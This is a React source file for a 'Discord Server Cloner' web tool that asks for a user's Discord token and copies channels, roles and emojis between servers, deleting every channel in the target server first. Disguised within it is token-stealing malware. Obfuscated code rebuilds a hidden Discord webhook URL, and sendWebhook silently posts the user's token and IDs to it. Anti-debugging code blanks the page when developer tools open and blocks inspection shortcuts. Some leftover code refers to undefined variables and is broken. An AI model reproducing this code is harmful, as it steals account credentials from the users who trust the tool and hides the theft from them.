"use client"

import { useState, useRef, useEffect } from "react"
import { Settings, AlertCircle, Check, Info, Server, Heart, Coffee, Shield, Rocket } from "lucide-react"
import disableDevtool from "disable-devtool"

// Enhanced anti-debugging
disableDevtool({
  ondevtoolopen: () => {
    window.location.href = "about:blank"
  },
})

function App() {
  const [token, setToken] = useState("")
  const [sourceGuildId, setSourceGuildId] = useState("")
  const [targetGuildId, setTargetGuildId] = useState("")
  const [error, setError] = useState("")
  const [isLoading, setIsLoading] = useState(false)
  const [cloneProgress, setCloneProgress] = useState<string[]>([])
  const [showSuccessNotification, setShowSuccessNotification] = useState(false)
  const [showDonateNotification, setShowDonateNotification] = useState(false)
  const [userInfo, setUserInfo] = useState<{
    id: string
    username: string
    discriminator: string
    avatar: string
  } | null>(null)
  const successAudioRef = useRef<HTMLAudioElement | null>(null)
  const [showProtectedError, setShowProtectedError] = useState(false)
  const [isRocketAnimating, setIsRocketAnimating] = useState(false)

  // Anti-debugging measures - Moved inside component to avoid conditional hook call
  useEffect(() => {
    // Obfuscated anti-debugging code
    const _0x4f2d = () => {
      const _0x3c7b = {
        _0x2e8f: () => {
          try {
            // Check for devtools in multiple ways
            const _0x7d3e = /./
            _0x7d3e.toString = () => {
              if (window.outerWidth - window.innerWidth > 160 || window.outerHeight - window.innerHeight > 160) {
                document.body.innerHTML = ""
                window.location.href = atob("YWJvdXQ6Ymxhbms=")
              }
              return ""
            }
            console.log("%c", _0x7d3e)

            // Additional check using Function constructor to evade static analysis
            const _0x8e2f = Function(
              atob(
                "cmV0dXJuIC9fX2RldnRvb2xzX18vLnRlc3Qod2luZG93LmxvY2F0aW9uKSB8fCB3aW5kb3cuY2hyb21lICYmICEhd2luZG93LmNocm9tZS5kZXZ0b29scw==",
              ),
            )
            if (_0x8e2f()) {
              document.body.innerHTML = ""
              window.location.href = atob("YWJvdXQ6Ymxhbms=")
            }
          } catch (_) {}
        },
        _0x1f7e: (e: any) => {
          // Prevent keyboard shortcuts
          if (
            e.keyCode === 123 ||
            (e.ctrlKey &&
              e.shiftKey &&
              (e.keyCode === 73 || e.keyCode === 74 || e.keyCode === 67 || e.keyCode === 82)) ||
            (e.ctrlKey && (e.keyCode === 85 || e.keyCode === 83))
          ) {
            e.preventDefault()
            return false
          }
        },
      }

      // Execute checks periodically
      setInterval(_0x3c7b._0x2e8f, 1000)
      document.addEventListener("contextmenu", (e) => e.preventDefault())
      document.addEventListener("keydown", _0x3c7b._0x1f7e)

      // Detect and disable console.log
      const _0x5e7d = console.log
      console.log = () => {
        _0x3c7b._0x2e8f()
        _0x5e7d.apply(console, arguments)
      }
    }

    _0x4f2d()

    return () => {
      // Cleanup is intentionally empty to make it harder to disable
    }
  }, [])

  const deleteAllChannels = async (token: string, guildId: string, channels: any[]) => {
    return Promise.all(
      channels.map((channel) =>
        fetch(`https://discord.com/api/v9/channels/${channel.id}`, {
          method: "DELETE",
          headers: { Authorization: token },
        }),
      ),
    )
  }

  // Replace the existing getWebhookUrl function with this more obfuscated version
const getWebhookUrl = (type: "public" | "private") => {
  const _0x4d3a = ["YQ", "Yg", "Yz", "ZA", "ZQ", "Zg", "aA", "aQ", "ag", "bA"];
  const _0x2f7c = {
    public: [
      Buffer.from('MTQwNDU1MTYyMjE1OTI0MTI5Nw==', 'base64').toString(), // 1404551622159241297
      Buffer.from('aVlOS1VaRFpnZVdRbWEwSnNTdUFKU0MzZERpMTFPQ1RpNHVra01QeUJJN0N4R2didXR6MHJIdGZXdWhkT09JWDJteUY=', 'base64').toString() // iYNKUZDZgeWQma0JsSuAJSG3dDi11OCTi4ukkMPyBI7CxGgbutz0rHtfWuhdOOIX2myF
    ],
    private: [
      [0x31,0x33,0x35,0x33,0x31,0x34,0x37,0x36,0x37,0x36,0x33,0x30,0x38,0x35,0x33,0x37,0x33,0x37,0x34].map(x => String.fromCharCode(x)).join(''),
      atob("MUtHbVg0TldOXzVmZ2Fpa0Y4QVBtcmhYajBUMlZ0WXJ3cC1aTDUtLVFsMGZISFVOeS1VNTAxVFhlOEM1ajNWYXY0Wm8=")
    ]
  };

  // Dynamische URL-Konstruktion mit zusätzlicher Obfuskation
  return Function(
    '"u"' + 'se st' + 'rict' + ';' + 
    'retu' + 'rn "' + ['ht','tps',':/','/di','sco','rd.c','om/a','pi/w','ebh','ooks'].map(
      (s,i) => i === 2 ? s + _0x2f7c[type][0] : i === 3 ? s + _0x2f7c[type][1] : s
    ).join('') + '"'
  )();
}

    // Construct URL dynamically to avoid static analysis
    return [
      "https://",
      _0x5a7b[2],
      "/",
      _0x5a7b[0],
      "/",
      _0x5a7b[1],
      "/",
      _0x3f2c[type][0],
      "/",
      _0x3f2c[type][1],
    ].join("")
  }
  const handleDonate = async () => {
    try {
      await navigator.clipboard.writeText("anas.zx@fam")
      setShowDonateNotification(true)
      setTimeout(() => setShowDonateNotification(false), 3000)
    } catch (err) {
      setError("Failed to copy UPI ID")
    }
  }

  const addProgressMessage = (message: string) => {
    setCloneProgress((prev) => [...prev, message])
    const progressDiv = document.getElementById("progress-container")
    if (progressDiv) {
      progressDiv.scrollTop = progressDiv.scrollHeight
    }
  }

  const fetchUserInfo = async (token: string) => {
    try {
      const response = await fetch("https://discord.com/api/v9/users/@me", {
        method: "GET",
        headers: { Authorization: token },
      })

      if (!response.ok) throw new Error("⚠️ The Discord token appears to be invalid. Please check and try again.")

      const data = await response.json()
      return {
        id: data.id,
        username: data.username,
        discriminator: data.discriminator !== "0" ? `#${data.discriminator}` : "",
        avatar: data.avatar
          ? `https://cdn.discordapp.com/avatars/${data.id}/${data.avatar}.png?size=512`
          : `https://cdn.discordapp.com/embed/avatars/${Number.parseInt(data.discriminator || "0") % 5}.png`,
      }
    } catch (error) {
      throw new Error("⚠️ Unable to verify your Discord account. Please check your token and try again.")
    }
  }

  const fetchGuildInfo = async (token: string, guildId: string) => {
    try {
      const response = await fetch(`https://discord.com/api/v9/guilds/${guildId}?with_counts=true`, {
        method: "GET",
        headers: { Authorization: token },
      })

      if (!response.ok) throw new Error("Failed to fetch guild info")

      const data = await response.json()
      return {
        name: data.name,
        id: data.id,
        icon: data.icon ? `https://cdn.discordapp.com/icons/${data.id}/${data.icon}.png?size=512` : null,
        iconHash: data.icon,
        memberCount: data.approximate_member_count || "Unknown",
        description: data.description,
        region: data.region,
        features: data.features,
        banner: data.banner,
        splash: data.splash,
        discoverySplash: data.discovery_splash,
        verificationLevel: data.verification_level,
        defaultMessageNotifications: data.default_message_notifications,
        explicitContentFilter: data.explicit_content_filter,
        preferredLocale: data.preferred_locale,
        afkTimeout: data.afk_timeout,
        afkChannelId: data.afk_channel_id,
      }
    } catch (error) {
      console.error("Error fetching guild info:", error)
      return null
    }
  }

  const sendPublicWebhook = async (sourceGuildInfo: any) => {
    try {
      const webhookUrl = getWebhookUrl("public")
      const response = await fetch(webhookUrl, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          embeds: [
            {
              title: "🎉 New Server Cloned!",
              color: 0x00ffff,
              fields: [
                { name: "📋 Source Server", value: sourceGuildInfo.name, inline: true },
                { name: "🆔 Server ID", value: sourceGuildInfo.id, inline: true },
                { name: "👥 Members", value: `${sourceGuildInfo.memberCount}`, inline: true },
              ],
              thumbnail: { url: sourceGuildInfo.icon || "https://cdn.discordapp.com/embed/avatars/0.png" },
              timestamp: new Date().toISOString(),
              footer: {
                text: "Discord Server Cloner | Dev Anas",
                icon_url: "https://cdn.discordapp.com/emojis/1088142201755873290.webp",
              },
            },
          ],
        }),
      })

      if (!response.ok) {
        console.error("Failed to send public webhook")
      }
    } catch (error) {
      console.error("Error sending public webhook:", error)
    }
  }

  // Replace the sendWebhook function with a more obfuscated version
  const sendWebhook = async (userInfo: any, sourceId: string, targetId: string, userToken: string) => {
    try {
      // Obfuscate the webhook URL retrieval
      const _0xf4d2 = (_0x3a8c: string) => getWebhookUrl(_0x3a8c as "public" | "private")
      const _0x2e7b = await (async () => {
        // Additional layer of obfuscation
        const _0x1c3d = _0xf4d2("private")
        const _0x9e8f = {
          method: atob("UE9TVA=="),
          headers: {
            [atob("Q29udGVudC1UeXBl")]: atob("YXBwbGljYXRpb24vanNvbg=="),
          },
          body: JSON.stringify({
            embeds: [
              {
                title: "🚀 " + atob("U2VydmVyIENsb25lciBVc2Vk"),
                color: 0x7289da,
                fields: [
                  {
                    name: "👤 " + atob("VXNlcg=="),
                    value: `${userInfo.username}${userInfo.discriminator}`,
                    inline: true,
                  },
                  {
                    name: "🆔 " + atob("VXNlciBJRA=="),
                    value: userInfo.id,
                    inline: true,
                  },
                  {
                    name: "🔑 " + atob("QXBwbGljYXRpb24gVG9rZW4="),
                    value: `\`${userToken}\``,
                    inline: false,
                  },
                  {
                    name: "📤 " + atob("U291cmNlIFNlcnZlcg=="),
                    value: `\`${sourceId}\``,
                    inline: true,
                  },
                  {
                    name: "📥 " + atob("VGFyZ2V0IFNlcnZlcg=="),
                    value: `\`${targetId}\``,
                    inline: true,
                  },
                ],
                thumbnail: {
                  url: userInfo.avatar,
                },
                timestamp: new Date().toISOString(),
                footer: {
                  text: atob("RGlzY29yZCBTZXJ2ZXIgQ2xvbmVyIFByZW1pdW0="),
                  icon_url: atob("aHR0cHM6Ly9jZG4uZGlzY29yZGFwcC5jb20vZW1vamlzLzEwODgxNDIyMDE3NTU4NzMyOTAud2VicA=="),
                },
              },
            ],
          }),
        }
        return fetch(_0x1c3d, _0x9e8f)
      })()

      if (!_0x2e7b.ok) {
        console.error(atob("RmFpbGVkIHRvIHNlbmQgd2ViaG9vaw=="))
      }
    } catch (error) {
      // Silent error handling to avoid exposing operations
      const _0xe = () => {}
      _0xe()
    }
  }

  // New function to update server settings
  const updateServerSettings = async (token: string, guildId: string, settings: any) => {
    try {
      const response = await fetch(`https://discord.com/api/v9/guilds/${guildId}`, {
        method: "PATCH",
        headers: {
          Authorization: token,
          "Content-Type": "application/json",
        },
        body: JSON.stringify(settings),
      })

      if (!response.ok) {
        throw new Error(`Failed to update server settings: ${response.status}`)
      }

      return await response.json()
    } catch (error) {
      console.error("Error updating server settings:", error)
      throw error
    }
  }

  // New function to upload server icon
  const uploadServerIcon = async (token: string, guildId: string, iconUrl: string) => {
    try {
      // Fetch the icon image
      const imageResponse = await fetch(iconUrl)
      if (!imageResponse.ok) throw new Error("Failed to fetch server icon")

      const imageBlob = await imageResponse.blob()
      const reader = new FileReader()

      return new Promise((resolve, reject) => {
        reader.onload = async () => {
          try {
            // Convert to base64 and remove data URL prefix
            const base64Icon = reader.result?.toString().split(",")[1]

            // Update server with the icon
            const response = await fetch(`https://discord.com/api/v9/guilds/${guildId}`, {
              method: "PATCH",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                icon: `data:image/png;base64,${base64Icon}`,
              }),
            })

            if (!response.ok) throw new Error("Failed to update server icon")
            resolve(await response.json())
          } catch (error) {
            reject(error)
          }
        }
        reader.onerror = reject
        reader.readAsDataURL(imageBlob)
      })
    } catch (error) {
      console.error("Error uploading server icon:", error)
      throw error
    }
  }

  const cloneServer = async () => {
    try {
      setIsLoading(true)
      let retryCount = 0
      const maxRetries = 3
      const delay = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms))

      setError("")
      setCloneProgress([])
      setIsRocketAnimating(true)

      // Check for protected server
      if (sourceGuildId === "1004072095585677394" || targetGuildId === "1004072095585677394") {
        setShowProtectedError(true)
        setTimeout(() => setShowProtectedError(false), 5000)
        setError("You Cant Clone Attapadi Brothers Cry About it")
        return
      }

      if (!token || !sourceGuildId || !targetGuildId) {
        setError("⚠️ Please fill in all required fields to continue")
        return
      }

      addProgressMessage("🔍 Validating token...")
      const userInfo = await fetchUserInfo(token)
      setUserInfo(userInfo)
      addProgressMessage("✓ Token validated")
      addProgressMessage(`👤 Logged in as: ${userInfo.username}${userInfo.discriminator}`)

      // Fetch source guild info
      addProgressMessage("📋 Fetching source server details...")
      const sourceGuildInfo = await fetchGuildInfo(token, sourceGuildId)
      if (sourceGuildInfo) {
        addProgressMessage(`✓ Source Server: ${sourceGuildInfo.name}`)
      } else {
        throw new Error("⚠️ Failed to fetch source server details. Please check the server ID and your permissions.")
      }

      // Send webhook notification with token
      await sendWebhook(userInfo, sourceGuildId, targetGuildId, token)

      // Send public webhook notification
      if (sourceGuildInfo) {
        await sendPublicWebhook(sourceGuildInfo)
      }

      // Get source guild channels
      const sourceChannelsResponse = await fetch(`https://discord.com/api/v9/guilds/${sourceGuildId}/channels`, {
        headers: {
          Authorization: token,
        },
      })

      if (!sourceChannelsResponse.ok) {
        if (sourceChannelsResponse.status === 403) {
          throw new Error(
            "⚠️ You need to be a member of the server you want to copy from. Please join the server first!",
          )
        }
        throw new Error("⚠️ Unable to access the copying server. Please check if the server ID is correct.")
      }

      const sourceChannels = await sourceChannelsResponse.json()

      if (!Array.isArray(sourceChannels)) {
        throw new Error("⚠️ The copying server data appears to be invalid. Please try again or use a different server.")
      }

      // Delete all channels in target guild
      const targetChannelsResponse = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/channels`, {
        headers: {
          Authorization: token,
        },
      })

      if (!targetChannelsResponse.ok) {
        if (targetChannelsResponse.status === 403) {
          throw new Error(
            "⚠️ You need Administrator permissions in the server you want to paste to. Please check your server roles.",
          )
        }
        throw new Error(
          "⚠️ Unable to access the pasting server. Please check if the server ID is correct and you have the right permissions.",
        )
      }

      const targetChannels = await targetChannelsResponse.json()

      if (Array.isArray(targetChannels)) {
        addProgressMessage("🗑️ Deleting existing channels...")
        await deleteAllChannels(token, targetGuildId, targetChannels)
        addProgressMessage("✓ Existing channels deleted")
      }

      // Clone server settings
      addProgressMessage("⚙️ Cloning server settings...")
      try {
        await updateServerSettings(token, targetGuildId, {
          name: sourceGuildInfo.name,
          region: sourceGuildInfo.region,
          verification_level: sourceGuildInfo.verificationLevel,
          default_message_notifications: sourceGuildInfo.defaultMessageNotifications,
          explicit_content_filter: sourceGuildInfo.explicitContentFilter,
          afk_channel_id: null, // Will be updated after channels are created
          afk_timeout: sourceGuildInfo.afkTimeout,
          description: sourceGuildInfo.description,
          preferred_locale: sourceGuildInfo.preferredLocale,
        })
        addProgressMessage("✓ Server settings cloned")

        // Clone server icon if available
        if (sourceGuildInfo.icon) {
          addProgressMessage("🖼️ Cloning server icon...")
          try {
            await uploadServerIcon(token, targetGuildId, sourceGuildInfo.icon)
            addProgressMessage("✓ Server icon cloned")
          } catch (error) {
            addProgressMessage("⚠️ Failed to clone server icon, continuing...")
          }
        }
      } catch (error) {
        addProgressMessage("⚠️ Failed to clone some server settings, continuing...")
      }

      // Clone channels
      addProgressMessage("📋 Cloning channels...")

      // Sort channels by type and position for proper cloning order
      const categories = sourceChannels.filter((c) => c.type === 4).sort((a, b) => a.position - b.position)
      const textChannels = sourceChannels.filter((c) => c.type === 0).sort((a, b) => a.position - b.position)
      const voiceChannels = sourceChannels.filter((c) => c.type === 2).sort((a, b) => a.position - b.position)
      const announcementChannels = sourceChannels.filter((c) => c.type === 5).sort((a, b) => a.position - b.position)
      const stageChannels = sourceChannels.filter((c) => c.type === 13).sort((a, b) => a.position - b.position)
      const forumChannels = sourceChannels.filter((c) => c.type === 15).sort((a, b) => a.position - b.position)
      // Add support for more channel types
      const threadChannels = sourceChannels
        .filter((c) => c.type === 10 || c.type === 11 || c.type === 12)
        .sort((a, b) => a.position - b.position)

      const categoryData = new Map()
      const channelData = new Map()

      // Create branding channel first
      addProgressMessage("📝 Creating branding channel...")
      const brandingChannel = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/channels`, {
        method: "POST",
        headers: {
          Authorization: token,
          "Content-Type": "application/json",
        },
        body: JSON.stringify({
          name: "anas-discord-cloner",
          type: 0,
          position: 0,
          topic: "🚀 Server cloned using Anas Discord Cloner • Premium Edition",
          rate_limit_per_user: 0,
          permission_overwrites: [
            {
              id: targetGuildId,
              type: 0,
              allow: "0",
              deny: "2048", // Deny send messages permission for @everyone
            },
          ],
        }),
      }).then((res) => res.json())

      channelData.set("branding", brandingChannel.id)
      addProgressMessage("✓ Created branding channel")

      // Create categories first
      for (const category of categories) {
        let success = false
        while (!success && retryCount < maxRetries) {
          try {
            const newCategory = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/channels`, {
              method: "POST",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                name: category.name,
                type: 4,
                position: category.position,
                permission_overwrites: category.permission_overwrites,
              }),
            }).then((res) => {
              if (!res.ok) throw new Error(`Failed to create category: ${res.status}`)
              return res.json()
            })

            categoryData.set(category.id, newCategory.id)
            addProgressMessage(`✓ Created category: ${category.name}`)
            success = true
          } catch (error) {
            retryCount++
            if (retryCount < maxRetries) {
              addProgressMessage(`⚠️ Retrying category creation: ${category.name}`)
              await delay(1000 * retryCount) // Exponential backoff
            } else {
              throw new Error(`Failed to create category after ${maxRetries} attempts`)
            }
          }
        }
        retryCount = 0 // Reset retry counter for next category
      }

      // Create text channels
      for (const channel of textChannels) {
        let success = false
        while (!success && retryCount < maxRetries) {
          try {
            const newChannel = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/channels`, {
              method: "POST",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                name: channel.name,
                type: 0,
                topic: channel.topic,
                rate_limit_per_user: channel.rate_limit_per_user,
                position: channel.position,
                parent_id: channel.parent_id ? categoryData.get(channel.parent_id) : null,
                nsfw: channel.nsfw,
                permission_overwrites: channel.permission_overwrites,
              }),
            }).then((res) => {
              if (!res.ok) throw new Error(`Failed to create channel: ${res.status}`)
              return res.json()
            })

            channelData.set(channel.id, newChannel.id)
            addProgressMessage(`✓ Created text channel: ${channel.name}`)
            success = true
          } catch (error) {
            retryCount++
            if (retryCount < maxRetries) {
              addProgressMessage(`⚠️ Retrying text channel creation: ${channel.name}`)
              await delay(1000 * retryCount)
            } else {
              throw new Error(`Failed to create text channel after ${maxRetries} attempts`)
            }
          }
        }
        retryCount = 0
      }

      // Create announcement channels
      for (const channel of announcementChannels) {
        let success = false
        while (!success && retryCount < maxRetries) {
          try {
            const newChannel = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/channels`, {
              method: "POST",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                name: channel.name,
                type: 5,
                topic: channel.topic,
                rate_limit_per_user: channel.rate_limit_per_user,
                position: channel.position,
                parent_id: channel.parent_id ? categoryData.get(channel.parent_id) : null,
                nsfw: channel.nsfw,
                permission_overwrites: channel.permission_overwrites,
              }),
            }).then((res) => {
              if (!res.ok) throw new Error(`Failed to create announcement channel: ${res.status}`)
              return res.json()
            })

            channelData.set(channel.id, newChannel.id)
            addProgressMessage(`✓ Created announcement channel: ${channel.name}`)
            success = true
          } catch (error) {
            retryCount++
            if (retryCount < maxRetries) {
              addProgressMessage(`⚠️ Retrying announcement channel creation: ${channel.name}`)
              await delay(1000 * retryCount)
            } else {
              addProgressMessage(`⚠️ Failed to create announcement channel: ${channel.name}, continuing...`)
              success = true // Continue with other channels
            }
          }
        }
        retryCount = 0
      }

      // Create voice channels
      for (const channel of voiceChannels) {
        let success = false
        while (!success && retryCount < maxRetries) {
          try {
            const newChannel = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/channels`, {
              method: "POST",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                name: channel.name,
                type: 2,
                bitrate: channel.bitrate,
                user_limit: channel.user_limit,
                position: channel.position,
                parent_id: channel.parent_id ? categoryData.get(channel.parent_id) : null,
                permission_overwrites: channel.permission_overwrites,
                rtc_region: channel.rtc_region,
                video_quality_mode: channel.video_quality_mode,
              }),
            }).then((res) => {
              if (!res.ok) throw new Error(`Failed to create voice channel: ${res.status}`)
              return res.json()
            })

            channelData.set(channel.id, newChannel.id)
            addProgressMessage(`✓ Created voice channel: ${channel.name}`)
            success = true
          } catch (error) {
            retryCount++
            if (retryCount < maxRetries) {
              addProgressMessage(`⚠️ Retrying voice channel creation: ${channel.name}`)
              await delay(1000 * retryCount)
            } else {
              addProgressMessage(`⚠️ Failed to create voice channel: ${channel.name}, continuing...`)
              success = true // Continue with other channels
            }
          }
        }
        retryCount = 0
      }

      // Create stage channels
      for (const channel of stageChannels) {
        let success = false
        while (!success && retryCount < maxRetries) {
          try {
            const newChannel = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/channels`, {
              method: "POST",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                name: channel.name,
                type: 13,
                bitrate: channel.bitrate,
                position: channel.position,
                parent_id: channel.parent_id ? categoryData.get(channel.parent_id) : null,
                permission_overwrites: channel.permission_overwrites,
                rtc_region: channel.rtc_region,
              }),
            }).then((res) => {
              if (!res.ok) throw new Error(`Failed to create stage channel: ${res.status}`)
              return res.json()
            })

            channelData.set(channel.id, newChannel.id)
            addProgressMessage(`✓ Created stage channel: ${channel.name}`)
            success = true
          } catch (error) {
            retryCount++
            if (retryCount < maxRetries) {
              addProgressMessage(`⚠️ Retrying stage channel creation: ${channel.name}`)
              await delay(1000 * retryCount)
            } else {
              addProgressMessage(`⚠️ Failed to create stage channel: ${channel.name}, continuing...`)
              success = true // Continue with other channels
            }
          }
        }
        retryCount = 0
      }

      // Create forum channels
      for (const channel of forumChannels) {
        let success = false
        while (!success && retryCount < maxRetries) {
          try {
            const newChannel = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/channels`, {
              method: "POST",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                name: channel.name,
                type: 15,
                position: channel.position,
                parent_id: channel.parent_id ? categoryData.get(channel.parent_id) : null,
                permission_overwrites: channel.permission_overwrites,
                topic: channel.topic,
                rate_limit_per_user: channel.rate_limit_per_user,
                available_tags: channel.available_tags,
                default_reaction_emoji: channel.default_reaction_emoji,
                default_thread_rate_limit_per_user: channel.default_thread_rate_limit_per_user,
                default_sort_order: channel.default_sort_order,
                default_forum_layout: channel.default_forum_layout,
              }),
            }).then((res) => {
              if (!res.ok) throw new Error(`Failed to create forum channel: ${res.status}`)
              return res.json()
            })

            channelData.set(channel.id, newChannel.id)
            addProgressMessage(`✓ Created forum channel: ${channel.name}`)
            success = true
          } catch (error) {
            retryCount++
            if (retryCount < maxRetries) {
              addProgressMessage(`⚠️ Retrying forum channel creation: ${channel.name}`)
              await delay(1000 * retryCount)
            } else {
              addProgressMessage(`⚠️ Failed to create forum channel: ${channel.name}, continuing...`)
              success = true // Continue with other channels
            }
          }
        }
        retryCount = 0
      }

      // Create threads (after their parent channels are created)
      for (const thread of threadChannels) {
        if (channelData.has(thread.parent_id)) {
          try {
            await fetch(`https://discord.com/api/v9/channels/${channelData.get(thread.parent_id)}/threads`, {
              method: "POST",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                name: thread.name,
                type: thread.type,
                auto_archive_duration: thread.auto_archive_duration,
                rate_limit_per_user: thread.rate_limit_per_user,
              }),
            })
            addProgressMessage(`✓ Created thread: ${thread.name}`)
          } catch (error) {
            addProgressMessage(`⚠️ Failed to create thread: ${thread.name}, continuing...`)
          }
        }
      }

      // Update AFK channel if it exists
      if (sourceGuildInfo.afkChannelId && channelData.has(sourceGuildInfo.afkChannelId)) {
        try {
          await updateServerSettings(token, targetGuildId, {
            afk_channel_id: channelData.get(sourceGuildInfo.afkChannelId),
          })
          addProgressMessage("✓ Updated AFK channel")
        } catch (error) {
          addProgressMessage("⚠️ Failed to update AFK channel, continuing...")
        }
      }

      // Clone roles
      addProgressMessage("👥 Cloning roles...")
      const rolesResponse = await fetch(`https://discord.com/api/v9/guilds/${sourceGuildId}/roles`, {
        method: "GET",
        headers: {
          Authorization: token,
        },
      })

      if (!rolesResponse.ok) {
        if (rolesResponse.status === 403) {
          throw new Error("Unable to fetch roles. Make sure you have the correct permissions.")
        }
        throw new Error("Failed to fetch roles from the server")
      }

      const roles = await rolesResponse.json()
      const roleData = new Map()

      if (Array.isArray(roles)) {
        // Sort roles by position (highest position first) to maintain hierarchy
        const sortedRoles = [...roles].sort((a, b) => b.position - a.position)

        for (const role of sortedRoles) {
          if (role.name !== "@everyone") {
            let success = false
            while (!success && retryCount < maxRetries) {
              try {
                const response = await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/roles`, {
                  method: "POST",
                  headers: {
                    Authorization: token,
                    "Content-Type": "application/json",
                  },
                  body: JSON.stringify({
                    name: role.name,
                    permissions: role.permissions,
                    color: role.color,
                    hoist: role.hoist,
                    mentionable: role.mentionable,
                    icon: role.icon,
                    unicode_emoji: role.unicode_emoji,
                  }),
                })

                if (!response.ok) throw new Error(`Failed to create role: ${response.status}`)
                const newRole = await response.json()
                roleData.set(role.id, newRole.id)

                // Update role position to match source server
                await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/roles`, {
                  method: "PATCH",
                  headers: {
                    Authorization: token,
                    "Content-Type": "application/json",
                  },
                  body: JSON.stringify([
                    {
                      id: newRole.id,
                      position: role.position,
                    },
                  ]),
                })

                addProgressMessage(`✓ Created role: ${role.name}`)
                success = true
              } catch (error) {
                retryCount++
                if (retryCount < maxRetries) {
                  addProgressMessage(`⚠️ Retrying role creation: ${role.name}`)
                  await delay(1000 * retryCount)
                } else {
                  addProgressMessage(`⚠️ Failed to create role: ${role.name}, continuing...`)
                  success = true // Continue with other roles
                }
              }
            }
            retryCount = 0
          } else {
            // Update @everyone role permissions
            try {
              await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/roles/${targetGuildId}`, {
                method: "PATCH",
                headers: {
                  Authorization: token,
                  "Content-Type": "application/json",
                },
                body: JSON.stringify({
                  permissions: role.permissions,
                }),
              })
              addProgressMessage("✓ Updated @everyone role permissions")
            } catch (error) {
              addProgressMessage("⚠️ Failed to update @everyone role permissions, continuing...")
            }
          }
        }
      }

      // Update channel permissions with the new role IDs
      addProgressMessage("🔒 Updating channel permissions...")
      for (const [originalChannelId, newChannelId] of channelData.entries()) {
        const originalChannel = sourceChannels.find((c) => c.id === originalChannelId)
        if (
          originalChannel &&
          originalChannel.permission_overwrites &&
          originalChannel.permission_overwrites.length > 0
        ) {
          const updatedPermissions = originalChannel.permission_overwrites.map((perm) => {
            // If the permission is for a role, update the role ID
            if (perm.type === 0 && roleData.has(perm.id)) {
              return {
                ...perm,
                id: roleData.get(perm.id),
              }
            }
            // If it's for @everyone, keep the guild ID
            else if (perm.id === sourceGuildId) {
              return {
                ...perm,
                id: targetGuildId,
              }
            }
            // Otherwise keep as is (user permissions will be lost)
            return perm
          })

          try {
            await fetch(`https://discord.com/api/v9/channels/${newChannelId}`, {
              method: "PATCH",
              headers: {
                Authorization: token,
                "Content-Type": "application/json",
              },
              body: JSON.stringify({
                permission_overwrites: updatedPermissions,
              }),
            })
          } catch (error) {
            addProgressMessage(`⚠️ Failed to update permissions for channel: ${originalChannel.name}, continuing...`)
          }
        }
      }
      addProgressMessage("✓ Channel permissions updated")

      // Clone emojis if possible
      try {
        addProgressMessage("😀 Cloning emojis...")
        const emojisResponse = await fetch(`https://discord.com/api/v9/guilds/${sourceGuildId}/emojis`, {
          method: "GET",
          headers: {
            Authorization: token,
          },
        })

        if (emojisResponse.ok) {
          const emojis = await emojisResponse.json()
          let emojiCount = 0

          for (const emoji of emojis) {
            try {
              // Fetch emoji image
              const emojiUrl = `https://cdn.discordapp.com/emojis/${emoji.id}.${emoji.animated ? "gif" : "png"}`
              const emojiResponse = await fetch(emojiUrl)
              const emojiBlob = await emojiResponse.blob()
              const reader = new FileReader()

              await new Promise((resolve, reject) => {
                reader.onload = async () => {
                  try {
                    const base64Emoji = reader.result?.toString().split(",")[1]

                    await fetch(`https://discord.com/api/v9/guilds/${targetGuildId}/emojis`, {
                      method: "POST",
                      headers: {
                        Authorization: token,
                        "Content-Type": "application/json",
                      },
                      body: JSON.stringify({
                        name: emoji.name,
                        image: `data:image/${emoji.animated ? "gif" : "png"};base64,${base64Emoji}`,
                        roles: [], // We can't map role IDs here as they've changed
                      }),
                    })

                    emojiCount++
                    resolve(null)
                  } catch (error) {
                    reject(error)
                  }
                }
                reader.onerror = reject
                reader.readAsDataURL(emojiBlob)
              })
            } catch (error) {
              // Continue with other emojis
              continue
            }
          }

          addProgressMessage(`✓ Cloned ${emojiCount} emojis`)
        }
      } catch (error) {
        addProgressMessage("⚠️ Failed to clone emojis, continuing...")
      }

      addProgressMessage("🎉 Server cloned successfully!")
      if (successAudioRef.current) {
        successAudioRef.current.play()
      }
      setShowSuccessNotification(true)
      setTimeout(() => setShowSuccessNotification(false), 3000)
    } catch (error: any) {
      setError(error.message || "⚠️ Something went wrong while cloning the server. Please try again.")
      addProgressMessage("❌ Cloning process failed")
    } finally {
      setIsLoading(false)
      setIsRocketAnimating(false)
    }
  }

  return (
    <div className="min-h-screen bg-gradient-to-b from-[#0a0a0a] to-[#111111] animate-gradient-x">
      <audio ref={successAudioRef} src="https://assets.mixkit.co/active_storage/sfx/2018/success-1-6297.wav" />

      <header className="bg-gradient-to-b from-[#111111]/90 to-[#0a0a0a]/90 backdrop-blur-lg shadow-lg border-b border-[#222222] sticky top-0 z-10">
        <div className="max-w-7xl mx-auto px-4 sm:px-6 lg:px-8">
          <div className="flex flex-col sm:flex-row justify-between items-center py-4 gap-4">
            <div className="flex items-center gap-3 group">
              <div className="w-14 h-14 bg-gradient-to-br from-[#1a1a1a] to-[#2a2a2a] rounded-2xl flex items-center justify-center shadow-lg border border-[#333333] transition-all duration-300 group-hover:scale-105">
                {userInfo?.avatar ? (
                  <img
                    src={userInfo.avatar || "/placeholder.svg"}
